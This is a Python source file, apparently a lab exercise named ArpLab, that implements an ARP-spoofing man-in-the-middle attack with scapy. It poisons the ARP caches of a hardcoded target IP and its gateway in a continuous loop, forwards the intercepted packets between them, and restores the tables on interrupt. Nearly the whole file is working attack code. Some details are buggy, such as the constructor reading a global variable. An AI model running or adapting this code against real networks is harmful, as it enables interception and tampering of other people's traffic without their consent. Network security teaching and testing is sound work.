import os
import scapy.all as scapy   #sniff, show
from scapy.layers.l2 import Ether, sendp
import threading
import socket


class ArpLab:
    def __init__(self, target_ip):
        self.target_ip = target_ip
        self.iface , self.gateway = self.get_interface_and_gateway(target_ip)
        self.my_mac = scapy.get_if_hwaddr(self.iface)
        self.target_mac = self.get_mac(target)
        self.spoof_mac = self.get_mac(self.gateway)


    def get_interface_and_gateway(self, target_ip):
        # Create a UDP socket (no packets are actually sent)
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        
        # Connect to the target IP so the OS selects the correct interface
        s.connect((target_ip, 80))
        
        # Get the local IP address that the OS selected
        local_ip = s.getsockname()[0]
        s.close()
        
        # Find which interface owns this IP
        self.iface = None
        lines = os.popen("ip -o addr show").read().splitlines()
        
        for line in lines:
            if local_ip in line:
                self.iface = line.split()[1].replace(":", "")
                break
        
        # Get the default gateway for that interface
        gateway = None
        routes = os.popen("ip route show default").read().splitlines()
        
        for r in routes:
            if self.iface in r:
                # Example: "default via 192.168.1.1 dev eth0 ..."
                parts = r.split()
                gateway = parts[2]  # the IP after 'via'
                break
        
        return self.iface, gateway


    def packets_forwarding(self, packet):
        if packet.haslayer(scapy.IP):
            ip_src = packet[scapy.IP].src
            ip_dst = packet[scapy.IP].dst
            if ip_src == self.target_ip and ip_dst == self.gateway:
                ether_frame = Ether(dst=self.spoof_mac, src=self.my_mac) / packet
                sendp(ether_frame, iface=self.iface)
            elif ip_src == self.gateway and ip_dst == self.target_ip:
                ether_frame = Ether(dst=self.target_mac, src=self.my_mac) / packet
                sendp(ether_frame, iface=self.iface)


    def get_mac(self, ip):
        request = scapy.ARP(pdst=ip)
        broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
        final_packet = broadcast / request
        answer = scapy.srp(final_packet, iface=self.iface, timeout=2, verbose=False)[0]
        if answer:
            mac = answer[0][1].hwsrc
            return mac
        else:
            raise Exception(f"Could not get MAC address for {ip}")

    def spoof(self, target, spoofed):
        mac = self.get_mac(target)
        packet = scapy.ARP(op=2, hwdst=mac, pdst=target, psrc=spoofed)

        scapy.send(packet, iface=self.iface, verbose=False)
        print(f"Spoofing {target} pretending to be {spoofed}")

    def restore(self, dest_ip, source_ip):
        dest_mac = self.get_mac(dest_ip)
        source_mac = self.get_mac(source_ip)
        packet = scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
        scapy.send(packet, iface=self.iface, verbose=False)
        print(f"Restoring {dest_ip} to its original state.")



    def run(self):
        try:
            while True:
                self.spoof(self.target_ip, self.gateway)  # Spoof the target IP
                self.spoof(self.gateway, self.target_ip)  # Spoof the spoofed IP
        except KeyboardInterrupt:
            print("Detected CTRL+C. Restoring ARP tables... Please wait.")
            self.restore(self.target_ip, self.gateway)
            self.restore(self.gateway, self.target_ip)

            print("ARP tables restored.")
            exit(0)


if __name__ == "__main__":
    if os.geteuid() != 0:
        print("Run as root.")
        exit(1)

    # global target

    # target = input("Enter target IP:")
    target = "10.1.0.11"
    arp = ArpLab(target)
# sniff(filter="ether src {arp.target_mac} or ether src {arp.spoof_mac}", store=False)

    thread = threading.Thread(target=lambda: scapy.sniff(filter = "ether proto 0x8100", store=False,prn=arp.packets_forwarding))
    thread.start()

    arp.run()
    thread.join()